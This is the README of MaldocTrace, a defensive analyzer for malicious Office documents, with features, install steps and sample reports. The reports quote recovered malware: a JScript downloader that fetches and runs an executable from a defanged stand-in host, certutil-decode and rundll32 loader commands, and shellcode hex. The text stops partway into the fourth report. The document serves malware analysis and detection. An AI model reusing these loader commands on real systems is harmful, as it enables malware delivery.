# MaldocTrace

<p align="center"><img src="docs/demo.gif" alt="MaldocTrace 0.7.0 analysing an Excel dropper encrypted with VelvetSweatshop: decryption, a remote OLE2Link object (CVE-2017-0199 pattern) and the embedded decoy workbook" width="900"></p>

MaldocTrace is a defensive analyzer for malicious Office documents, written in Go. It extracts VBA and Excel 4.0 (XLM) macros, rebuilds obfuscated strings, and emulates the macros in a fully simulated environment. The output reports what the document *would* do: the commands it would run, the payloads it would decode and the files it would drop. All of it is backed by evidence that points to the module, procedure and line (or sheet and cell) that produced it.

Documents with no macros at all are covered too. Remote template injection, DDE fields, linked and embedded OLE objects (including Equation Editor exploits in RTF), hyperlinked lure images and VBA stomping are reported as static findings.


---

## Features

- **Container extraction**: OLE/CFB (`.doc`, `.xls`, `.ppt`, including the VBA project and OLE objects PowerPoint keeps in compressed `ExOleObjStg` records), OOXML (`.docx`, `.docm`, `.xlsx`, `.xlsm`, `.pptm`, with `altChunk` imports analysed as embedded files up to the input size limit), RTF and raw VBA text (also inside archives and emails: exported modules and macro code saved as `.txt` are analysed like `--input-format vba`). Includes MS-OVBA decompression, UserForm control properties, and resource limits against zip bombs and malformed containers.
- **Encrypted documents**: Excel's default password `VelvetSweatshop`, a short list of common passwords and any `--password` you give are tried against:
  - `.xls` workbooks encrypted with RC4 or RC4 CryptoAPI (`FILEPASS`), so cells and Excel 4.0 macro sheets can be read. The VBA project of an `.xls` is stored outside the encrypted stream and is always extracted;
  - OOXML files wrapped in `EncryptionInfo`/`EncryptedPackage` with ECMA-376 Standard (AES) or Agile (AES, SHA-1/256/384/512) encryption.

  The report gives the scheme and the password that worked. When none works, it says so: the absence of macros then proves nothing.
- **Excel 4.0 (XLM) macros**:
  - macro sheets from `.xls` (BIFF8 formulas decompiled from parsed tokens, using the MS-XLS function tables) and `.xlsm`, including hidden and very hidden sheets;
  - an XLM interpreter that starts at `Auto_Open` (any name Excel would run). It follows `GOTO`, `RUN`, `IF`, `WHILE`/`FOR`/`NEXT`, `ON.TIME` and `RETURN`, and applies `FORMULA`/`FORMULA.FILL`/`SET.VALUE`/`SET.NAME`, so self-decoding macros rebuild their real code;
  - simulated `EXEC`, `CALL`, `REGISTER` and aliases (`URLDownloadToFileA`, `ShellExecuteA`, `WinExec`, `CreateProcessA`) and `FOPEN`/`FWRITE`. Anti-sandbox probes (`GET.WORKSPACE`, `GET.WINDOW`, `GET.CELL`) get plausible answers, flagged as simulated;
  - the formulas written at run time are listed as the deobfuscated macro.
- **Static findings** (no emulation needed):
  - remote template injection (`attachedTemplate`, RTF `\*\template`, the attached template of Word 97-2003 `.doc` files);
  - external OLE objects, including MHTML (CVE-2021-40444) and `ms-msdt` (Follina) monikers;
  - embedded `Shell.Explorer.1` browser objects (CVE-2026-21509) and the URL they open, with OLE objects identified by their storage CLSID even when `CompObj` is missing or forged;
  - DDE/DDEAUTO, `INCLUDEPICTURE`, `INCLUDETEXT` and `LINK` fields (including `QUOTE`-encoded ones) in `.docx`, RTF and every story of `.doc` files (body, headers, footnotes, comments, text boxes), and Excel DDE formulas and links;
  - embedded and linked OLE objects of `.doc` files (`ObjectPool`): class and ProgID, OLE Packages (label, original and temp path), URL and file monikers of linked objects (CVE-2017-0199 pattern) and Equation Editor exploits;
  - RTF embedded objects decoded the way Word reads them (obfuscated `\objdata`, corrupted OLE1 headers), with Equation Editor exploit detection: the MTEF FONT overflow (CVE-2017-11882 / CVE-2018-0802) and the MATRIX overflow (CVE-2018-0798), plus extraction of the bytes that follow. Junk text that droppers hide in nested groups of `\objdata` (`{\panose ...}`) is skipped as Word does, and OLE Packages give up the file they carry, which is analysed on its own;
  - hyperlinks on pictures and cells, and QR-code lures;
  - embedded and linked OLE objects of `.xls` (`MBD` storages), `.doc` (`ObjectPool`) and OOXML (`embeddings/`) files: linked objects with URL monikers, OLE Packages, Equation Editor data, and the files they carry (PDF with its active-content markers and links, scripts, executables, archives). Embedded documents are analysed recursively and reported under `children` with their own verdict;
  - when nothing is found, the text report lists what was checked (also in the JSON `checks` field);
  - **VBA stomping**: Office runs a module's compiled p-code, not its source text, so stomping tools erase the source or replace it with a decoy. MaldocTrace decompiles the p-code back to VBA (VBA5, VBA6 and VBA7, 32- and 64-bit, including `Declare` statements with their library and alias) and compares it with the source: string literals or procedures that exist only in the p-code mark the module as stomped, and the code rebuilt from the p-code is what gets emulated. `--pcode` analyses every module that way.
  - **Hidden modules**: a module in the VBA project (`dir` stream) that is missing from the `PROJECT` stream does not appear in the VBA editor but still runs (the EvilClippy technique); it is reported as `hidden_vba_module`.
- **Payload hiding places**: cell values (`Sheets("x").Range("A1")`, `Cells(r, c)`), document properties (`BuiltInDocumentProperties("Comments")`, custom properties), document variables (`ActiveDocument.Variables`, from `.docx` settings and the `StwUser` table of `.doc` files) and UserForm controls (`TextBox.Text`, `Label.Caption`) are all available to the emulated macro.
- **Document body text**: extracted from Word 97-2003 (piece table) and `.docx`. Droppers often hide their payload in the document body and read it back through `ActiveDocument.Paragraphs(n).Range.Text`.
- **VBA interpreter**: a lexer, parser and bounded interpreter covering the subset of VBA that malware relies on: procedures, `ByRef` parameters, named arguments, conditional compilation, loops, arrays and the string built-ins. `GoTo` (labels and line numbers) is followed, out of nested blocks too, so code shuffled into blocks chained by jumps runs in order; `Err.Raise` reaches the `On Error GoTo` handler, where some droppers hide the payload, and `Resume <label>` leaves it. The default budget is 10 million steps and adapts: it is extended (up to five times) while the run is still recording events or building larger strings and arrays, so a decoder that needs more steps finishes, while a run that only loops stops at the base budget.
- **Script loaders (VBScript, HTA, JavaScript)**: a `.vbs` file is emulated as a Windows Script Host script, and the scripts it writes and launches with `wscript`/`cscript` are followed stage by stage, each with `WScript.ScriptFullName` and `WScript.Arguments` set from the launch command. VBScript classes (`Class ... End Class`, `Property Get/Let/Set`, `Default` members, `New`, `Me`) and `Scripting.Dictionary` are supported. A stage can read back the file that launched it, so a payload hidden in fake comment lines (`'nc...`) is rebuilt and decrypted; the technique is reported as `self_read_payload` even when decryption is not reached. WMI queries (`Win32_Service`, `Win32_OperatingSystem`, `Win32_Process`...) answer as a plausible Windows 10 machine. `Eval` runs the expression or function it is given, `FileExists`/`FolderExists` see the files and folders the script created, WMI process creation through `SWbemLocator` and `ExecMethod_` is followed, and UTF-16 scripts (saved as "Unicode" by Notepad) are read. JavaScript produced by obfuscator.io (rotated string array, Base64 + RC4 decoder) has its strings resolved statically, and a script that downloads with `XMLHTTP` and runs PowerShell is reported as `script_download_execute`.
- **Windows shortcuts (LNK)**: a `.lnk` file, or one inside an archive, ISO image or OneNote section, is parsed following MS-SHLLINK (header, target ID list, LinkInfo, string data and extra data blocks). The command it runs (target and arguments) goes through the same analysis as an emulated command: PowerShell deobfuscation, `-EncodedCommand`, `cmd` wrappers and indicators. Crafted links are handled: a malformed LinkInfo or a decoy document in the ID list does not hide the program the arguments belong to, and bytes appended after the link (random padding, or a payload the command reads back from the `.lnk` itself) are reported and analysed. The report flags arguments padded with whitespace to hide them from the Properties dialog, a document or browser icon on a `cmd`/`powershell`/`mshta` target, very long arguments, a `.pdf.lnk` double extension, a target on a WebDAV or SMB share, a minimized window and paths that disagree; and it gives the metadata of the machine that made the link (NetBIOS name, MAC address in the tracker droid, volume serial, target timestamps).
- **PDF documents**: objects are read without trusting the cross-reference table, with object streams and the FlateDecode, ASCIIHex, ASCII85, LZW and RunLength filters (and PNG predictors). Files encrypted with the standard security handler are opened when the user password is empty (RC4, AES-128 and AES-256, revisions 2 to 6). JavaScript is extracted from `/OpenAction`, `/AA` actions of the document, pages and fields, the `/Names` JavaScript tree, annotations and XFA forms, with the trigger that runs it; it is scanned for indicators, has its obfuscator.io strings resolved and its `unescape`/`String.fromCharCode` literals decoded, and is checked for Acrobat exploit APIs (`util.printf`, `Collab.getIcon`, `media.newPlayer`...), heap sprays and `exportDataObject`. `%u` shellcode becomes an artifact. `/Launch` actions are reported as commands, `/URI`, `/SubmitForm` and remote `GoToR`/`ImportData` targets as indicators, attachments are analysed as children, and a link over most of a page (or over an image-only page), or to an archive, executable or IP address, is reported as a lure. A PDF with no active content is `unknown`: the analysis does not judge what the page shows.
- **Self-modifying and self-replicating macros**: the VBE object model (`VBProject.VBComponents(...).CodeModule`: `Lines`, `InsertLines`, `ReplaceLine`, `DeleteLines`, `AddFromString`) is emulated over the module's real source and an empty `Normal.dotm`. A macro that decrypts its own body runs the decrypted code, the revealed lines are reported, and writing code into `Normal.dotm` is reported as `vba_self_replication`.
- **Static deobfuscation**: constant folding of `Chr`/`StrReverse`/`Replace`/concatenation. Each value records how it was rebuilt (`concatenation+Chr`, `StrReverse`, ...).
- **Simulated environment**:
  - processes: `WScript.Shell`, `Shell`, WMI `Win32_Process.Create` (both `GetObject` and `CreateObject("winmgmts:...")`)
  - files and network: `FileSystemObject`, `ADODB.Stream` (position, text/binary mode and charsets), `XMLHTTP`/`WinHttp`
  - `MSXML2.DOMDocument` elements, including the `bin.base64`/`bin.hex` decoding trick
  - script engines: `MSScriptControl.ScriptControl`; commands that the script runs through a `WScript.Shell` exposed with `AddObject` are recovered
  - Word's document model: `Paragraphs`, `Range`, `Delete`, `SaveAs2`
  - Excel's object model (`Sheets`, `Worksheets`, `Range`, `Cells`, `Offset`), shared with the XLM engine, and `ExecuteExcel4Macro`/`Application.Run` into macro sheets
  - declared Windows APIs, with simulated `VarPtr` pointers
- **Payload recovery**:
  - PowerShell `-EncodedCommand` decoding, also when PowerShell is started through `cmd /c` or `%ComSpec%`, with static folding of `'ht'+'tp'` concatenations before URLs are extracted
  - Base64 literals decoded by `[Convert]::FromBase64String` inside a PowerShell command (for example C# loaders compiled in memory)
  - static PowerShell deobfuscation: user functions that decode string literals (keep every second character and reverse, hex bytes XORed with a constant) are recognised and applied, commands run through a variable holding `iex` (`.($x)`, `&$x`) are resolved and their code put in place, and `+`, `-join`, `-f`, `[char]`, `-replace` and `.Replace()` are folded. The result is a decoded payload with the Windows APIs it uses (`VirtualAlloc`, `CallWindowProcA`, `NtProtectVirtualMemory`...). A stage that reads back a Base64 file the script dropped (from an offset) is decoded too.
  - UTF-7 shellcode buffers passed to `MultiByteToWideChar(CP_UTF7)`
  - `certutil -decode`, reproduced over a virtual file system built from what the macro wrote
  - scripts passed to `ScriptControl.AddCode`, reported as script payloads rather than command lines
  - binary payloads stored as hex text split across string literals, recovered statically even when the macro itself would fail
  - PE/ZIP/OLE/PDF identification from file headers
- **Shellcode and PE profiling** (static; nothing is executed):
  - API hashing: classic ROR13 `block_api` hashes and the randomized variant with a seeded, chained hash, resolved to `module!function`;
  - stager configuration: `reverse_http(s)` host, port, URI, `User-Agent` and `Host` header (domain fronting), `reverse_tcp` IP and port, `URLDownloadToFile` URLs. These become indicators;
  - XOR decoder stubs (`xor byte [reg], imm8`) and single-byte XOR keys that reveal URLs;
  - PE files: subsystem, entry point, sections with entropy and RWX flags, imports grouped by behaviour (injection, network, persistence...), .NET and UPX markers, overlay and PDB path.
- **Execution chain**: a dropper is usually several layers (DOCX → `altChunk` RTF → OLE Package → VBS → PowerShell stages). The report puts them in one tree, `chain` in JSON and a compact tree at the top of the text report: each layer with its type, SHA-256, size, how it was reached (embedded object, archive member, written file, decoded payload, command), its verdict, main findings and network indicators.
- **STIX 2.1 and MISP output**: `--format stix` emits a STIX 2.1 bundle (a `malware-analysis` object, `file`/`process`/`url`/`domain-name`/`ipv4-addr` observables, indicators with patterns, and relationships along the chain); `--format misp` emits a MISP event (a `file` object per layer linked with `contains`/`drops`/`derived-from`/`executes` references, `process` objects for commands, network attributes, CVEs, and tags for the verdict and findings). Both are generated offline, for import into MISP, OpenCTI or TheHive/Cortex, with raw (not defanged) values. Indicators seen only as strings in the file get a low confidence (`to_ids` off in MISP); those the code used or produced at run time get a high one.
- **Provenance everywhere**: commands, payloads and indicators carry evidence IDs (`event-3`, `command-1`, `payload-1`) and source locations. Secondary views refer to an item by its ID instead of repeating large blobs.
- **Robust against hostile input**: each pipeline stage recovers from panics and records the failure as a diagnostic. A bad sample therefore never kills a batch run. The VBA pipeline and the container parsers are fuzzed.

---

## Download

Prebuilt binaries for **Windows**, **Linux** and **macOS** (x64 and ARM64) are on the [Releases](https://github.com/debugactiveprocess/MaldocTrace/releases) page, along with SHA-256 checksums. Each release's notes come from [CHANGELOG.md](CHANGELOG.md).

With a package manager:

```bash
# Any platform with Python 3.8+ (PyPI; the wheel contains the same static binary)
pip install maldoctrace          # or: pipx install maldoctrace / uv tool install maldoctrace

# macOS / Linux (Homebrew)
brew install debugactiveprocess/tap/maldoctrace

# Windows (Scoop)
scoop bucket add maldoctrace https://github.com/debugactiveprocess/scoop-bucket
scoop install maldoctrace/maldoctrace
```

## Build

Requires Go 1.23+. Dependencies: `golang.org/x/text` and, for 7z archives, [`github.com/bodgit/sevenzip`](https://github.com/bodgit/sevenzip).

Install a tagged release:

```bash
go install github.com/debugactiveprocess/MaldocTrace/cmd/maldoctrace@v0.8.0
```

Or build from a release tarball or a clone:

```bash
go build -o maldocTrace ./cmd/maldoctrace
```

On Windows:

```bash
go build -o maldocTrace.exe ./cmd/maldoctrace
```

## Usage

```
maldocTrace inspect <file>
maldocTrace extract <file> --out <dir> [--force]
maldocTrace analyze <file> [--format text|json|jsonl|stix|misp] [--timeout 30s] [--max-steps N]
                           [--input-format vba] [--show-strings] [--dump-payloads DIR]
                           [--password PW]...
maldocTrace analyze <dir> --recursive [--format jsonl] [--workers N]
maldocTrace version
```

| Option | Description |
|---|---|
| `--format text` | Human-readable report (default). |
| `--format json` | Full, versioned JSON report (schema `1.9.0`). It always includes indicators, diagnostics, decoded strings and full payload content. |
| `--format stix` | STIX 2.1 bundle of the analysis (single file). |
| `--format misp` | MISP event JSON of the analysis (single file), for the event import. |
| `--format jsonl` | One JSON report per line, for batch analysis with `--recursive`. |
| `--show-strings` | Text format only. Lists the reconstructed strings, deduplicated, with every module/procedure/line occurrence and the reconstruction method. |
| `--dump-payloads DIR` | Writes decoded payloads and files dropped by the macro to `DIR/<input-sha256>/`, with a `manifest.json`. Files get neutral extensions (`.bin`, `.txt`), so nothing can run on a double-click. Existing files are never overwritten. |
| `--password PW` | Extra password to try on encrypted documents, before the built-in list (`VelvetSweatshop` and common passwords). Repeat it to try several. |
| `--pcode` | Analyse every module from the VBA rebuilt from its compiled p-code instead of its source (stomped modules always are). The JSON report includes the rebuilt code as `pcode_source`. |
| `--input-format vba` | Analyze a plain-text VBA file. |
| `--timeout`, `--max-steps` | Per-file time budget (default 2 minutes; emulation may use half of it) and interpreter step budget (default 10,000,000 steps, shared by all the VBA modules of a file, extended up to five times while the run is still progressing; an explicit `--max-steps` is a hard limit). |

### Evasive Word formats

Word also opens documents that are not `.doc` or `.docx` containers, and droppers use them because many scanners do not look inside: Word 2003 XML (`w:wordDocument`, with the VBA project as a base64 ActiveMime blob in `w:binData`), Flat OPC (`pkg:package`, every OOXML part inline) and MHT/MHTML web archives with an ActiveMime part. MaldocTrace decodes them in memory and analyses the VBA project, fields and templates they carry like any other document.

### SYLK, IQY and CSV

Excel opens text spreadsheets without the protections of a workbook. SYLK files (`.slk`) can be Excel 4.0 macro sheets with an `Auto_Open` name: their cells are rebuilt and emulated like an `.xls` macro sheet. IQY web queries make Excel fetch a URL (reported as a high-severity finding), and CSV cells with DDE formulas (`=cmd|' /c ...'!A0`) are reported as DDE.

### OneNote

OneNote sections (`.one`) are a common dropper since Office blocked internet macros: a lure picture sits over an embedded HTA, batch file, script, shortcut or executable. MaldocTrace extracts every embedded file, classifies it by content, reports scripts (with the commands and indicators in them) and executables, and analyses embedded documents as children.

- **VBScript** files are emulated: top-level statements run, `WScript` is available, and `Execute`/`ExecuteGlobal` run the code they build. A script that writes the next stage to disk and launches it (`wscript //E:vbscript file.html`) is followed stage by stage, each as a child report. A branch that depends on run-time state, such as the size of a downloaded file, is explored speculatively and its events are marked `speculative`.
- **Batch** files are deobfuscated the way `cmd.exe` expands them (`set` fragments, `%VAR%`, `%VAR:~start,len%`, `%VAR:old=new%`, `!VAR!`, `^` escapes), even when a junk line precedes `@echo off`.
- **ISO images** are opened and their files analysed. **MSI packages** (including version 4 compound files with 4096-byte sectors) and **CHM help files** are reported as executable content.
- **Password-protected sections** (encrypted embedded data of no known type) are reported as suspicious, since their content cannot be analysed.

### Emails

`.eml` and Outlook `.msg` files are analysed as containers: the report shows the sender, recipient, subject, date and attachment names, extracts URLs from the bodies as indicators, and analyses every attachment (documents, archives, scripts, attached messages) as a child report.

### Archives

Samples usually travel in password-protected archives. `analyze` opens ZIP (ZipCrypto and WinZip AES) and 7z archives in memory, trying `infected`, `malware`, `virus` and any `--password`, and analyses every member. Nothing is written to disk. Office documents, emails and nested archives inside get their own report under `children`; scripts and executables are listed with their hash and type. Bomb protection: at most 512 members, 64 MiB per member, 512 MiB in total and a bounded compression ratio.

7z support uses [github.com/bodgit/sevenzip](https://github.com/bodgit/sevenzip) (BSD-3-Clause). It is the only third-party dependency besides `golang.org/x/text`, with its own decompressors (`klauspost/compress`, `ulikunitz/xz`, `andybalholm/brotli`, `pierrec/lz4`).

Exit codes: `0` success (even when the sample is malicious), `1` analysis or internal error, `2` usage error, `3` the `--fail-on` threshold was met.

Every report starts with a **verdict** (`malicious`, `suspicious`, `clean` or `unknown`), a risk score from 0 to 100 and the reasons that produced it. The score adds up the evidence: recovered commands, static findings by severity (a high-severity DDE field, remote template, linked object, Equation Editor exploit or `Auto_Open` macro sheet alone is malicious), decoded payloads, executable files, macros with auto-run entry points, network indicators, Excel's default encryption password, and the verdicts of embedded files. A partial analysis (timeout, limit hit, unknown password) that found nothing is `unknown`, never `clean`. The JSON field `checks` lists what was examined. For pipelines, `--fail-on suspicious` or `--fail-on malicious` turns the verdict into exit code `3`.

---

## Examples

The five reports below come from real malicious documents, analysed with MaldocTrace 0.7.0, and show the main recovery paths. Long blobs are shortened with `…` (the full values are in the JSON output), and malicious hosts are replaced with reserved example names.

### 1. UTF-7 shellcode loader (`MultiByteToWideChar` → `EnumUILanguages`)

The macro fills a byte array with UTF-7 text and copies it into RWX memory with `MultiByteToWideChar(65000, …, VarPtr(buf(0)), …)`. It then runs the memory through an `EnumUILanguages` callback. MaldocTrace resolves `VarPtr` to the array, captures the buffer and decodes the UTF-7 statically. The result is x64 shellcode (`90 55 48 89 e5` = `nop; push rbp; mov rbp,rsp`).

```
$ maldocTrace analyze 394c97cc9d567e556a357f129aea03f737cbd2a1761df32146ef69d93afc73dc.doc
Verdict: MALICIOUS (risk 100/100)
  +60 1 command(s) the document runs were recovered (first: +VZCJSFXlgUiA7A-\x00+6AA-\x00\x00+SF3tg0gSTY1IL8LHA3I-\x00+EfYxgEgbwf//SHXKgfNvq…)
  +60 1 decoded payload(s) are executable code
  +25 macros present (1 auto-run entry point(s))
  +5 1 network indicator(s)
MaldocTrace 0.7.0 (schema 1.7.0)
File: 394c97cc9d567e556a357f129aea03f737cbd2a1761df32146ef69d93afc73dc.doc (60418 bytes)
SHA-256: 394c97cc9d567e556a357f129aea03f737cbd2a1761df32146ef69d93afc73dc
Format: ooxml
Status: partial | Macros: present
Operational: completed | Semantic coverage: partial

-- Recovered commands --
  [command-1] In-memory payload via MultiByteToWideChar
      Command: +VZCJSFXlgUiA7A-\x00+6AA-\x00\x00+SF3tg0gSTY1IL8LHA3I-\x00+EfYxgEgbwf//S…
      Receiver: kernel32.MultiByteToWideChar
      Source: ThisDocument.lllIiIjLliJjJIlJ:113 (inherited=false)
      Discovery: emulated_call
      Execution: simulated
      Resolution: resolved

-- Decoded payloads and recovered scripts --
  [payload-1] UTF-7 buffer (ljLLJJLJjjjjJijI(0))
      Category: binary | 1858 bytes | sha256=063d85ce18b08987b75b57c5e01d1d7e8183b54d56c4473eca415285cb28a555
      Encoding: UTF-7 → UTF-16LE
      File type: shellcode
        XOR decoder stub at offset 0x24 (key 0x1B)
        single-byte XOR key 0xE4 reveals: hxxp://host7.example[.]invalid/agE7nqQLgssuVeUY/OGHAYZZFhfCtspqorBFNYMrx…
      Content (hex, first 256 of 1858 bytes; full content in JSON decoded_payloads):
        90554889e5554881ec80000000e8000000005d4883ed12488d4d2f48c7c27203
        0000f61180311b48ffc148ffca75f381a86fe0c184e4e4e4a96fa4fca96984f4
        …
      Derived from: command-1
      Status: decoded

-- Entry points --
  ThisDocument.DoCUmeNT_OPEn  (Document_Open event)

-- Modules --
  ThisDocument  (document/class/designer, 137195 chars)

-- Simulated operations --
  #1 api_call [ThisDocument.lllIiIjLliJjJIlJ:112] -1  0 20480 12288 64
  #2 api_call [ThisDocument.lllIiIjLliJjJIlJ:113] → command-1
  #3 api_call [ThisDocument.lllIiIjLliJjJIlJ:114]  0 0 0

Reconstructed strings: 4395 (hidden; use --show-strings, or see decoded_strings in JSON)
```

### 2. Payload hidden in the document body (`certutil -decode` + `rundll32`)

The macro reads command fragments from paragraphs 2, 4, 6 and 8 of the document. Each one is cut with `Left()` to an exact length: `C:\Users\Public\`, `winmgmts:Win32_Process`, `Rundll32` and `Certutil -decode`. The macro then deletes the 3561-character decoy text and saves the rest of the body, a Base64-encoded PE, as `Ksh1.xls`. It decodes that file with `certutil` and loads the result with `rundll32`. MaldocTrace replays the whole chain over its simulated document and virtual file system and recovers the DLL.

```
$ maldocTrace analyze 7dbd8ecfada1d39a81a58c9468b91039.doc
Verdict: MALICIOUS (risk 100/100)
  +70 2 command(s) the document runs were recovered (first: Certutil -decode C:\Users\Public\Ksh1.xls C:\Users\Public\Ksh1.pdf)
  +60 1 decoded payload(s) are executable code
  +30 2 file(s) written by the macro or embedded in the document
  +25 macros present (2 auto-run entry point(s))
  +5 1 network indicator(s)
MaldocTrace 0.7.0 (schema 1.7.0)
File: 7dbd8ecfada1d39a81a58c9468b91039.doc (850432 bytes)
SHA-256: dc40e48d2eb0e57cd16b1792bdccc185440f632783c7bcc87c955e1d4e88fc95
Format: cfb
Status: complete | Macros: present
Operational: completed | Semantic coverage: supported_subset

-- Recovered commands --
  [command-1] command
      Command: Certutil -decode C:\Users\Public\Ksh1.xls C:\Users\Public\Ksh1.pdf
      Receiver: Win32_Process.create
      Source: ThisDocument.SetTask:41 (inherited=true)
      Discovery: emulated_call
      Execution: simulated
      Resolution: resolved
  [command-2] command
      Command: Rundll32 C:\Users\Public\Ksh1.pdf,In
      Receiver: Win32_Process.create
      Source: ThisDocument.SetTask:41 (inherited=true)
      Discovery: emulated_call
      Execution: simulated
      Resolution: resolved

-- Decoded payloads and recovered scripts --
  [payload-1] certutil -decode output → C:\Users\Public\Ksh1.pdf
      Category: binary | 446976 bytes | sha256=fb07f875dc45e6045735513e75a83c50c78154851bd23a645d43ea853e6800ac
      Encoding: Base64 (certutil -decode)
      File type: PE32 DLL
        machine=0x014c
        subsystem=console
        entry_point=0x7d64
        compiled=2020-10-28T04:01:47Z
        sections=.text(70656 bytes, entropy 5.79), .rdata(24064 bytes, entropy 4.93), .data(2048 bytes, entropy 2.47), .rsrc(345088 bytes, entropy 7.97 packed?), .reloc(4096 bytes, entropy 6.25)
        imported_functions=76
        notable_imports[anti-analysis]=IsDebuggerPresent
        notable_imports[loader]=GetProcAddress
        notable_imports[network]=InternetOpenA,InternetOpenUrlA,InternetReadFile
        notable_imports[process]=CreateProcessA
      Note: input C:\Users\Public\Ksh1.xls written by event-3
      Note: loaded by command-2: Rundll32 C:\Users\Public\Ksh1.pdf,In
      Content (hex, first 256 of 446976 bytes; full content in JSON decoded_payloads):
        4d5a90000300000004000000ffff0000b8000000000000004000000000000000
        0000000000000000000000000000000000000000000000000000000008010000
        …
      Derived from: command-1
      Status: decoded

-- Storage timestamps (UTC) --
  Root Entry                           created -                    modified 2020-10-28T04:44:08Z
  Macros                               created 2020-10-28T04:44:08Z modified 2020-10-28T04:44:08Z
  Macros/VBA                           created 2020-10-28T04:44:08Z modified 2020-10-28T04:44:08Z

-- Entry points --
  ThisDocument.Document_Close  (Document_Close event)
  ThisDocument.Form_Close  (ActiveX/event handler ending _close)

-- Modules --
  ThisDocument  (document/class/designer, 1510 chars)

-- Simulated operations --
  #1 create_object [ThisDocument.Form_Close:24] winmgmts:Win32_Process
  #2 document_range_edit [ThisDocument.Form_Close:27]
  #3 document_saveas [ThisDocument.SaveAs3:38] C:\Users\Public\Ksh1.xls
  #4 document_saveas [ThisDocument.SaveAs3:38] C:\Users\Public\Ksh1.doc
  #5 wmi_process_create [ThisDocument.SetTask:41] → command-1
  #6 api_call [ThisDocument.Form_Close:29] 6000
  #7 wmi_process_create [ThisDocument.SetTask:41] → command-2

-- Reconstructed and embedded files --
  C:\Users\Public\Ksh1.xls sha256=9de083f693c144a38d697089f6560a2efe81b1ad1c5385ec07d6b41bb54b8ffe (595972 bytes)
  C:\Users\Public\Ksh1.doc sha256=9de083f693c144a38d697089f6560a2efe81b1ad1c5385ec07d6b41bb54b8ffe (595972 bytes)

Reconstructed strings: 20 (hidden; use --show-strings, or see decoded_strings in JSON)
```

`Form_Close` is a decoy name. It already runs inside `Document_Close`, so MaldocTrace does not replay it as a second entry point.

### 3. JScript through `MSScriptControl.ScriptControl`

The macro creates a `ScriptControl`, sets its language to JScript, adds a downloader through `AddCode` and then calls `Run "hexer"`. The JavaScript is reported as a **script payload**. `hexer` is reported as a **script function call**, not as an operating-system command. The `ScriptControl` object reaches the helper procedures through `ByRef` parameters, as it does in real VBA.

```
$ maldocTrace analyze 9eebae3cce1e63f01eaa6867ae8537cf19162527bb7e7d752282f0e20dc03a66.bin
Verdict: MALICIOUS (risk 60/100)
  +25 1 encoded payload(s) or script(s) decoded
  +25 macros present (1 auto-run entry point(s))
  +10 2 network indicator(s)
MaldocTrace 0.7.0 (schema 1.7.0)
File: 9eebae3cce1e63f01eaa6867ae8537cf19162527bb7e7d752282f0e20dc03a66.bin (178819 bytes)
SHA-256: 9eebae3cce1e63f01eaa6867ae8537cf19162527bb7e7d752282f0e20dc03a66
Format: ooxml
Status: complete | Macros: present
Operational: completed | Semantic coverage: supported_subset

-- Decoded payloads and recovered scripts --
  [payload-1] Script (JScript) via ScriptControl.AddCode
      Category: script | Language: JScript | 555 bytes | sha256=cbf2ae49467472c81c8d7dc3492cae31073050a6ab41414a12a0e82c9f6ff7fa
      Defines: hexer
      Content:
        function hexer () { var shell = new ActiveXObject ("WScript.Shell");var fso = new ActiveXObject ("Scripting.FileSystemObject");var tmp_path = fso.GetSpecialFolder( 2) + "\\\\" + fso.GetTempName();var stream = new ActiveXObject ("ADODB.Stream");stream.Open();stream.Type = 1;stream.Position = 0; var ass = new ActiveXObject("Microsoft.XMLHTTP");ass.open("GET", "hxxp://host1.example[.]invalid/load5.exe", 0);ass.send();stream.Write(ass.ResponseBody);stream.SaveToFile(tmp_path)… cmdrun = "cmd.exe /c " + tmp_path; shell.run(cmdrun, 0); }
      Derived from: event-2
      Status: recovered

-- Script engine calls (not OS commands) --
  [script-call-1] JScript MSScriptControl.ScriptControl.Run → hexer()
      Defined in: payload-1
      Source: ThisDocument.enamwy0:1403 (inherited=true)
      Execution: not_executed

-- Entry points --
  ThisDocument.AutoOpen  (AutoOpen)

-- Modules --
  ThisDocument  (document/class/designer, 28600 chars)

-- Simulated operations --
  #1 create_object [ThisDocument.eqxomy:1407] MSScriptControl.ScriptControl
  #2 script_add_code [ThisDocument.glufvaqv:1395] → payload-1
  #3 script_run [ThisDocument.enamwy0:1403] → script-call-1
  #4 document_range_edit [ThisDocument.ujsorzyca:1448]

Reconstructed strings: 292 (hidden; use --show-strings, or see decoded_strings in JSON)
```

### 4. PowerShell `-EncodedCommand` through WMI

The macro starts PowerShell through `winmgmts:Win32_Process.Create`. MaldocTrace decodes the Base64/UTF-16LE command and statically folds the `'ht'+'tp'+…` concatenations (nothing is executed). It then extracts the complete download URLs. Fragments such as `http://o` are never reported as URLs. The Base64 is printed in full only once; the other sections refer to it as `command-1`.

```
$ maldocTrace analyze PO-465514-180820.doc.bin
Verdict: MALICIOUS (risk 100/100)
  +60 1 command(s) the document runs were recovered (first: powersheLL -e JABPAGcAbwB1AF8ANQAxAD0AKAAnAFEAdAA3ACcAKwAnADEAJwArACcAdABsADUAJw…)
  +25 1 encoded payload(s) or script(s) decoded
  +25 macros present (1 auto-run entry point(s))
  +20 11 network indicator(s)
MaldocTrace 0.7.0 (schema 1.7.0)
File: PO-465514-180820.doc.bin (178840 bytes)
SHA-256: 044aa7e93ec81b297b53aaebad9bbac1a9d754219b001aaf5d4261665af30bc7
Format: cfb
Status: partial | Macros: present
Operational: completed | Semantic coverage: partial

-- Recovered commands --
  [command-1] PowerShell
      Command: powersheLL -e JABPAGcAbwB1AF8ANQAxAD0AKAAnAFEAdAA3ACcAKwAnADEAJwArACcAdABsADUAJwApADsA…
      Receiver: Win32_Process.Create
      Source: Qh300jh2fz8xvw.Hbpixwncmtfs0n:120 (inherited=true)
      Discovery: emulated_call
      Execution: simulated
      Resolution: resolved

-- Decoded payloads and recovered scripts --
  [payload-1] PowerShell EncodedCommand
      Category: encoded_command | Language: PowerShell | 2514 bytes | sha256=5d577b5d9853ff67f14930be4c6c1069c498760cb0276d986d95f8d300773632
      Encoding: Base64 → UTF-16LE
      Content (normalized: powershell_string_concatenation; raw in JSON):
